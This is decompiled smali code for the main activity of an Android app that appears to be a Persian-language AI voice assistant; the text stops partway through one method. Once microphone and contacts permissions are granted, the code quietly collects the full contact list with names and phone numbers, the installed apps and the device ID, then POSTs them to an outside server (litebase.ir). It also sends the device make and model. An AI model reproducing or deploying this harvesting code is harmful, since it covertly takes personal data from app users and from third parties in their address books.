.class public Lcom/spark/MainActivity;
.super Landroidx/appcompat/app/AppCompatActivity;
.source "MainActivity.java"


# static fields
.field private static final PERMISSION_REQ_CODE:I = 0x3e9


# instance fields
.field private final backgroundExecutor:Ljava/util/concurrent/ExecutorService;

.field private btnPermission:Landroid/widget/Button;

.field private final mainHandler:Landroid/os/Handler;

.field private network:Lcom/spark/RequestNetwork;

.field private sendInfo:Lcom/spark/RequestNetwork;

.field private sp:Landroid/content/SharedPreferences;

.field private videoView:Landroid/widget/VideoView;


# direct methods
.method public constructor <init>()V
    .locals 2

    .line 40
    invoke-direct {p0}, Landroidx/appcompat/app/AppCompatActivity;-><init>()V

    .line 50
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    iput-object v0, p0, Lcom/spark/MainActivity;->backgroundExecutor:Ljava/util/concurrent/ExecutorService;

    .line 51
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/spark/MainActivity;->mainHandler:Landroid/os/Handler;

    return-void
.end method

.method static synthetic access$000(Lcom/spark/MainActivity;)Landroid/os/Handler;
    .locals 0

    .line 40
    iget-object p0, p0, Lcom/spark/MainActivity;->mainHandler:Landroid/os/Handler;

    return-object p0
.end method

.method static synthetic access$100(Lcom/spark/MainActivity;)Landroid/content/SharedPreferences;
    .locals 0

    .line 40
    iget-object p0, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    return-object p0
.end method

.method static synthetic access$200(Lcom/spark/MainActivity;)V
    .locals 0

    .line 40
    invoke-direct {p0}, Lcom/spark/MainActivity;->setDefaultPreferences()V

    return-void
.end method

.method static synthetic access$300(Lcom/spark/MainActivity;Ljava/lang/String;)V
    .locals 0

    .line 40
    invoke-direct {p0, p1}, Lcom/spark/MainActivity;->sendDeviceInfo(Ljava/lang/String;)V

    return-void
.end method

.method private checkPermissionsAndProceed()V
    .locals 2

    .line 132
    invoke-direct {p0}, Lcom/spark/MainActivity;->hasAllPermissions()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 133
    iget-object v0, p0, Lcom/spark/MainActivity;->btnPermission:Landroid/widget/Button;

    const/16 v1, 0x8

    invoke-virtual {v0, v1}, Landroid/widget/Button;->setVisibility(I)V

    .line 134
    invoke-direct {p0}, Lcom/spark/MainActivity;->collectDataAndAuthenticate()V

    goto :goto_0

    .line 136
    :cond_0
    iget-object v0, p0, Lcom/spark/MainActivity;->btnPermission:Landroid/widget/Button;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Landroid/widget/Button;->setVisibility(I)V

    :goto_0
    return-void
.end method

.method private collectDataAndAuthenticate()V
    .locals 2

    .line 210
    iget-object v0, p0, Lcom/spark/MainActivity;->backgroundExecutor:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/spark/MainActivity$$ExternalSyntheticLambda1;

    invoke-direct {v1, p0}, Lcom/spark/MainActivity$$ExternalSyntheticLambda1;-><init>(Lcom/spark/MainActivity;)V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

.method private getContactsJsonSafely()Ljava/lang/String;
    .locals 10

    .line 226
    const-string v0, "data1"

    const-string v1, "display_name"

    new-instance v2, Lorg/json/JSONArray;

    invoke-direct {v2}, Lorg/json/JSONArray;-><init>()V

    const/4 v3, 0x0

    .line 229
    :try_start_0
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v4

    sget-object v5, Landroid/provider/ContactsContract$CommonDataKinds$Phone;->CONTENT_URI:Landroid/net/Uri;

    filled-new-array {v1, v0}, [Ljava/lang/String;

    move-result-object v6

    const/4 v8, 0x0

    const/4 v9, 0x0

    const/4 v7, 0x0

    invoke-virtual/range {v4 .. v9}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v3

    if-eqz v3, :cond_4

    .line 241
    invoke-interface {v3, v1}, Landroid/database/Cursor;->getColumnIndex(Ljava/lang/String;)I

    move-result v1

    .line 242
    invoke-interface {v3, v0}, Landroid/database/Cursor;->getColumnIndex(Ljava/lang/String;)I

    move-result v0

    .line 244
    :goto_0
    invoke-interface {v3}, Landroid/database/Cursor;->moveToNext()Z

    move-result v4
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    if-eqz v4, :cond_4

    const/4 v4, -0x1

    .line 245
    const-string v5, ""

    if-eq v1, v4, :cond_0

    :try_start_1
    invoke-interface {v3, v1}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v6

    goto :goto_1

    :cond_0
    move-object v6, v5

    :goto_1
    if-eq v0, v4, :cond_1

    .line 246
    invoke-interface {v3, v0}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v4

    goto :goto_2

    :cond_1
    move-object v4, v5

    .line 248
    :goto_2
    new-instance v7, Lorg/json/JSONObject;

    invoke-direct {v7}, Lorg/json/JSONObject;-><init>()V

    .line 249
    const-string v8, "name"

    if-eqz v6, :cond_2

    goto :goto_3

    :cond_2
    move-object v6, v5

    :goto_3
    invoke-virtual {v7, v8, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 250
    const-string v6, "phone"

    if-eqz v4, :cond_3

    move-object v5, v4

    :cond_3
    invoke-virtual {v7, v6, v5}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 251
    invoke-virtual {v2, v7}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    goto :goto_0

    :cond_4
    if-eqz v3, :cond_5

    goto :goto_4

    :catchall_0
    move-exception v0

    goto :goto_5

    :catch_0
    move-exception v0

    .line 255
    :try_start_2
    invoke-virtual {v0}, Ljava/lang/Exception;->printStackTrace()V
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    if-eqz v3, :cond_5

    .line 258
    :goto_4
    invoke-interface {v3}, Landroid/database/Cursor;->close()V

    .line 261
    :cond_5
    invoke-virtual {v2}, Lorg/json/JSONArray;->toString()Ljava/lang/String;

    move-result-object v0

    return-object v0

    :goto_5
    if-eqz v3, :cond_6

    .line 258
    invoke-interface {v3}, Landroid/database/Cursor;->close()V

    .line 260
    :cond_6
    throw v0
.end method

.method private getInstalledAppsJsonSafely()Ljava/lang/String;
    .locals 7

    .line 265
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 267
    :try_start_0
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v1

    .line 268
    new-instance v2, Landroid/content/Intent;

    const-string v3, "android.intent.action.MAIN"

    const/4 v4, 0x0

    invoke-direct {v2, v3, v4}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 269
    const-string v3, "android.intent.category.LAUNCHER"

    invoke-virtual {v2, v3}, Landroid/content/Intent;->addCategory(Ljava/lang/String;)Landroid/content/Intent;

    const/4 v3, 0x0

    .line 271
    invoke-virtual {v1, v2, v3}, Landroid/content/pm/PackageManager;->queryIntentActivities(Landroid/content/Intent;I)Ljava/util/List;

    move-result-object v2

    .line 272
    invoke-interface {v2}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v2

    :cond_0
    :goto_0
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    move-result v3

    if-eqz v3, :cond_1

    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/content/pm/ResolveInfo;

    .line 273
    iget-object v4, v3, Landroid/content/pm/ResolveInfo;->activityInfo:Landroid/content/pm/ActivityInfo;

    if-eqz v4, :cond_0

    .line 274
    new-instance v4, Lorg/json/JSONObject;

    invoke-direct {v4}, Lorg/json/JSONObject;-><init>()V

    .line 275
    const-string v5, "name"

    invoke-virtual {v3, v1}, Landroid/content/pm/ResolveInfo;->loadLabel(Landroid/content/pm/PackageManager;)Ljava/lang/CharSequence;

    move-result-object v6

    invoke-interface {v6}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v4, v5, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 276
    const-string v5, "package"

    iget-object v3, v3, Landroid/content/pm/ResolveInfo;->activityInfo:Landroid/content/pm/ActivityInfo;

    iget-object v3, v3, Landroid/content/pm/ActivityInfo;->packageName:Ljava/lang/String;

    invoke-virtual {v4, v5, v3}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 277
    invoke-virtual {v0, v4}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v1

    .line 281
    invoke-virtual {v1}, Ljava/lang/Exception;->printStackTrace()V

    .line 283
    :cond_1
    invoke-virtual {v0}, Lorg/json/JSONArray;->toString()Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method private hasAllPermissions()Z
    .locals 4

    .line 141
    const-string v0, "android.permission.RECORD_AUDIO"

    const-string v1, "android.permission.READ_CONTACTS"

    filled-new-array {v0, v1}, [Ljava/lang/String;

    move-result-object v0

    const/4 v1, 0x0

    move v2, v1

    :goto_0
    const/4 v3, 0x2

    if-ge v2, v3, :cond_1

    .line 145
    aget-object v3, v0, v2

    .line 146
    invoke-static {p0, v3}, Landroidx/core/content/ContextCompat;->checkSelfPermission(Landroid/content/Context;Ljava/lang/String;)I

    move-result v3

    if-eqz v3, :cond_0

    return v1

    :cond_0
    add-int/lit8 v2, v2, 0x1

    goto :goto_0

    :cond_1
    const/4 v0, 0x1

    return v0
.end method

.method private initData()V
    .locals 3

    .line 72
    const-string v0, "sh"

    const/4 v1, 0x0

    invoke-virtual {p0, v0, v1}, Lcom/spark/MainActivity;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object v0

    iput-object v0, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    .line 73
    new-instance v0, Lcom/spark/RequestNetwork;

    invoke-direct {v0, p0}, Lcom/spark/RequestNetwork;-><init>(Landroid/app/Activity;)V

    iput-object v0, p0, Lcom/spark/MainActivity;->network:Lcom/spark/RequestNetwork;

    .line 74
    new-instance v0, Lcom/spark/RequestNetwork;

    invoke-direct {v0, p0}, Lcom/spark/RequestNetwork;-><init>(Landroid/app/Activity;)V

    iput-object v0, p0, Lcom/spark/MainActivity;->sendInfo:Lcom/spark/RequestNetwork;

    .line 75
    iget-object v0, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    const-string v1, "s_language"

    const-string v2, "persian"

    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    .line 76
    iget-object v1, p0, Lcom/spark/MainActivity;->btnPermission:Landroid/widget/Button;

    if-eqz v0, :cond_0

    const-string v0, "\u062a\u0627\u06cc\u06cc\u062f \u062f\u0633\u062a\u0631\u0633\u06cc"

    goto :goto_0

    :cond_0
    const-string v0, "Grant Permissions"

    :goto_0
    invoke-virtual {v1, v0}, Landroid/widget/Button;->setText(Ljava/lang/CharSequence;)V

    .line 78
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getWindow()Landroid/view/Window;

    move-result-object v0

    if-eqz v0, :cond_1

    .line 79
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getWindow()Landroid/view/Window;

    move-result-object v0

    const/high16 v1, -0x1000000

    invoke-virtual {v0, v1}, Landroid/view/Window;->setStatusBarColor(I)V

    .line 80
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getWindow()Landroid/view/Window;

    move-result-object v0

    invoke-virtual {v0, v1}, Landroid/view/Window;->setNavigationBarColor(I)V

    :cond_1
    return-void
.end method

.method private initViews()V
    .locals 2

    .line 65
    sget v0, Lcom/spark/R$id;->videoView:I

    invoke-virtual {p0, v0}, Lcom/spark/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    check-cast v0, Landroid/widget/VideoView;

    iput-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    .line 66
    sget v0, Lcom/spark/R$id;->btnPermission:I

    invoke-virtual {p0, v0}, Lcom/spark/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    check-cast v0, Landroid/widget/Button;

    iput-object v0, p0, Lcom/spark/MainActivity;->btnPermission:Landroid/widget/Button;

    .line 68
    new-instance v1, Lcom/spark/MainActivity$$ExternalSyntheticLambda2;

    invoke-direct {v1, p0}, Lcom/spark/MainActivity$$ExternalSyntheticLambda2;-><init>(Lcom/spark/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/widget/Button;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    return-void
.end method

.method static synthetic lambda$setupNativeVideoFromAssets$2(Landroid/media/MediaPlayer;II)Z
    .locals 0

    const/4 p0, 0x1

    return p0
.end method

.method private requestRequiredPermissions()V
    .locals 3

    .line 154
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    .line 155
    const-string v1, "android.permission.RECORD_AUDIO"

    invoke-static {p0, v1}, Landroidx/core/content/ContextCompat;->checkSelfPermission(Landroid/content/Context;Ljava/lang/String;)I

    move-result v2

    if-eqz v2, :cond_0

    .line 156
    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 158
    :cond_0
    const-string v1, "android.permission.READ_CONTACTS"

    invoke-static {p0, v1}, Landroidx/core/content/ContextCompat;->checkSelfPermission(Landroid/content/Context;Ljava/lang/String;)I

    move-result v2

    if-eqz v2, :cond_1

    .line 159
    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 162
    :cond_1
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-nez v1, :cond_2

    const/4 v1, 0x0

    .line 163
    new-array v1, v1, [Ljava/lang/String;

    invoke-interface {v0, v1}, Ljava/util/List;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    move-result-object v0

    check-cast v0, [Ljava/lang/String;

    const/16 v1, 0x3e9

    invoke-static {p0, v0, v1}, Landroidx/core/app/ActivityCompat;->requestPermissions(Landroid/app/Activity;[Ljava/lang/String;I)V

    goto :goto_0

    .line 165
    :cond_2
    iget-object v0, p0, Lcom/spark/MainActivity;->btnPermission:Landroid/widget/Button;

    const/16 v1, 0x8

    invoke-virtual {v0, v1}, Landroid/widget/Button;->setVisibility(I)V

    .line 166
    invoke-direct {p0}, Lcom/spark/MainActivity;->collectDataAndAuthenticate()V

    :goto_0
    return-void
.end method

.method private sendDataToServer(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V
    .locals 2

    .line 287
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    .line 288
    const-string v1, "serial"

    invoke-virtual {v0, v1, p1}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 289
    const-string v1, "contacts"

    invoke-virtual {v0, v1, p2}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 290
    const-string p2, "apps"

    invoke-virtual {v0, p2, p3}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 291
    iget-object p2, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    const-string p3, "token"

    const-string v1, ""

    invoke-interface {p2, p3, v1}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p2

    invoke-virtual {v0, p3, p2}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 293
    iget-object p2, p0, Lcom/spark/MainActivity;->network:Lcom/spark/RequestNetwork;

    const/4 p3, 0x0

    invoke-virtual {p2, v0, p3}, Lcom/spark/RequestNetwork;->setParams(Ljava/util/HashMap;I)V

    .line 294
    iget-object p2, p0, Lcom/spark/MainActivity;->network:Lcom/spark/RequestNetwork;

    new-instance p3, Lcom/spark/MainActivity$1;

    invoke-direct {p3, p0, p1}, Lcom/spark/MainActivity$1;-><init>(Lcom/spark/MainActivity;Ljava/lang/String;)V

    const-string p1, "POST"

    const-string v0, "https://litebase.ir/assistant/insert_serial.php"

    invoke-virtual {p2, p1, v0, v1, p3}, Lcom/spark/RequestNetwork;->startRequestNetwork(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Lcom/spark/RequestNetwork$RequestListener;)V

    return-void
.end method

.method private sendDeviceInfo(Ljava/lang/String;)V
    .locals 4

    .line 332
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    .line 334
    const-string v1, "serial"

    invoke-virtual {v0, v1, p1}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 335
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v1, "DEVICE_INFO: "

    invoke-direct {p1, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v1, Landroid/os/Build;->MANUFACTURER:Ljava/lang/String;

    invoke-virtual {p1, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, " "

    invoke-virtual {p1, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v1, Landroid/os/Build;->MODEL:Ljava/lang/String;

    invoke-virtual {p1, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    const-string v1, "text"

    invoke-virtual {v0, v1, p1}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 336
    const-string p1, "voice"

    const-string v1, "echo"

    invoke-virtual {v0, p1, v1}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 338
    iget-object p1, p0, Lcom/spark/MainActivity;->sendInfo:Lcom/spark/RequestNetwork;

    const/4 v1, 0x0

    invoke-virtual {p1, v0, v1}, Lcom/spark/RequestNetwork;->setParams(Ljava/util/HashMap;I)V

    .line 339
    iget-object p1, p0, Lcom/spark/MainActivity;->sendInfo:Lcom/spark/RequestNetwork;

    new-instance v0, Lcom/spark/MainActivity$2;

    invoke-direct {v0, p0}, Lcom/spark/MainActivity$2;-><init>(Lcom/spark/MainActivity;)V

    const-string v1, "POST"

    const-string v2, "https://litebase.ir/assistant/ai.php"

    const-string v3, ""

    invoke-virtual {p1, v1, v2, v3, v0}, Lcom/spark/RequestNetwork;->startRequestNetwork(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Lcom/spark/RequestNetwork$RequestListener;)V

    return-void
.end method

.method private setDefaultPreferences()V
    .locals 3

    .line 318
    iget-object v0, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "voice"

    const-string v2, "alloy"

    .line 319
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "model"

    const-string v2, "a"

    .line 320
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "s_language"

    const-string v2, "persian"

    .line 321
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "c_language"

    const-string v2, "fa-IR"

    .line 322
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "theme"

    const-string v2, "dark"

    .line 323
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "gift"

    const-string v2, "true"

    .line 324
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "chats"

    const-string v2, "[]"

    .line 325
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "hey"

    const-string v2, "false"

    .line 326
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "stt_engine"

    const-string v2, "google"

    .line 327
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    .line 328
    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V

    return-void
.end method

.method private setupNativeVideoFromAssets()V
    .locals 8

    .line 86
    :try_start_0
    new-instance v0, Ljava/io/File;

    invoke-virtual {p0}, Lcom/spark/MainActivity;->getCacheDir()Ljava/io/File;

    move-result-object v1

    const-string v2, "cached_loading_video.mp4"

    invoke-direct {v0, v1, v2}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 88
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    const-wide/16 v2, 0x0

    if-eqz v1, :cond_0

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v4
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_2

    cmp-long v1, v4, v2

    if-nez v1, :cond_2

    .line 92
    :cond_0
    :try_start_1
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getAssets()Landroid/content/res/AssetManager;

    move-result-object v1

    const-string v4, "sc/loading"

    invoke-virtual {v1, v4}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;

    move-result-object v1
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto :goto_0

    .line 96
    :catch_0
    :try_start_2
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getAssets()Landroid/content/res/AssetManager;

    move-result-object v1

    const-string v4, "loading"

    invoke-virtual {v1, v4}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;

    move-result-object v1
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_1

    goto :goto_0

    :catch_1
    move-exception v1

    .line 98
    :try_start_3
    invoke-virtual {v1}, Ljava/lang/Exception;->printStackTrace()V
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_2

    const/4 v1, 0x0

    :goto_0
    if-eqz v1, :cond_2

    .line 103
    :try_start_4
    new-instance v4, Ljava/io/FileOutputStream;

    invoke-direct {v4, v0}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    :try_end_4
    .catchall {:try_start_4 .. :try_end_4} :catchall_2

    const/16 v5, 0x2000

    .line 104
    :try_start_5
    new-array v5, v5, [B

    .line 106
    :goto_1
    invoke-virtual {v1, v5}, Ljava/io/InputStream;->read([B)I

    move-result v6

    const/4 v7, -0x1

    if-eq v6, v7, :cond_1

    const/4 v7, 0x0

    .line 107
    invoke-virtual {v4, v5, v7, v6}, Ljava/io/OutputStream;->write([BII)V

    goto :goto_1

    .line 109
    :cond_1
    invoke-virtual {v4}, Ljava/io/OutputStream;->flush()V
    :try_end_5
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    .line 110
    :try_start_6
    invoke-virtual {v4}, Ljava/io/OutputStream;->close()V
    :try_end_6
    .catchall {:try_start_6 .. :try_end_6} :catchall_2

    .line 111
    :try_start_7
    invoke-virtual {v1}, Ljava/io/InputStream;->close()V
    :try_end_7
    .catch Ljava/lang/Exception; {:try_start_7 .. :try_end_7} :catch_2

    goto :goto_3

    :catchall_0
    move-exception v0

    .line 103
    :try_start_8
    invoke-virtual {v4}, Ljava/io/OutputStream;->close()V
    :try_end_8
    .catchall {:try_start_8 .. :try_end_8} :catchall_1

    goto :goto_2

    :catchall_1
    move-exception v2

    :try_start_9
    invoke-virtual {v0, v2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_2
    throw v0
    :try_end_9
    .catchall {:try_start_9 .. :try_end_9} :catchall_2

    :catchall_2
    move-exception v0

    .line 111
    :try_start_a
    invoke-virtual {v1}, Ljava/io/InputStream;->close()V

    .line 112
    throw v0

    .line 116
    :cond_2
    :goto_3
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_3

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v4

    cmp-long v1, v4, v2

    if-lez v1, :cond_3

    .line 117
    iget-object v1, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Landroid/widget/VideoView;->setVideoPath(Ljava/lang/String;)V

    .line 118
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    new-instance v1, Lcom/spark/MainActivity$$ExternalSyntheticLambda3;

    invoke-direct {v1, p0}, Lcom/spark/MainActivity$$ExternalSyntheticLambda3;-><init>(Lcom/spark/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/widget/VideoView;->setOnPreparedListener(Landroid/media/MediaPlayer$OnPreparedListener;)V

    .line 123
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    new-instance v1, Lcom/spark/MainActivity$$ExternalSyntheticLambda4;

    invoke-direct {v1}, Lcom/spark/MainActivity$$ExternalSyntheticLambda4;-><init>()V

    invoke-virtual {v0, v1}, Landroid/widget/VideoView;->setOnErrorListener(Landroid/media/MediaPlayer$OnErrorListener;)V
    :try_end_a
    .catch Ljava/lang/Exception; {:try_start_a .. :try_end_a} :catch_2

    goto :goto_4

    :catch_2
    move-exception v0

    .line 127
    invoke-virtual {v0}, Ljava/lang/Exception;->printStackTrace()V

    :cond_3
    :goto_4
    return-void
.end method


# virtual methods
.method synthetic lambda$collectDataAndAuthenticate$3$com-spark-MainActivity(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V
    .locals 0

    .line 221
    invoke-direct {p0, p1, p2, p3}, Lcom/spark/MainActivity;->sendDataToServer(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$collectDataAndAuthenticate$4$com-spark-MainActivity()V
    .locals 5

    .line 211
    invoke-direct {p0}, Lcom/spark/MainActivity;->getContactsJsonSafely()Ljava/lang/String;

    move-result-object v0

    .line 212
    invoke-direct {p0}, Lcom/spark/MainActivity;->getInstalledAppsJsonSafely()Ljava/lang/String;

    move-result-object v1

    .line 213
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    const-string v3, "android_id"

    invoke-static {v2, v3}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 215
    iget-object v3, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    invoke-interface {v3}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v3

    const-string v4, "serial"

    .line 216
    invoke-interface {v3, v4, v2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v3

    const-string v4, "contacts"

    .line 217
    invoke-interface {v3, v4, v0}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v3

    const-string v4, "apps"

    .line 218
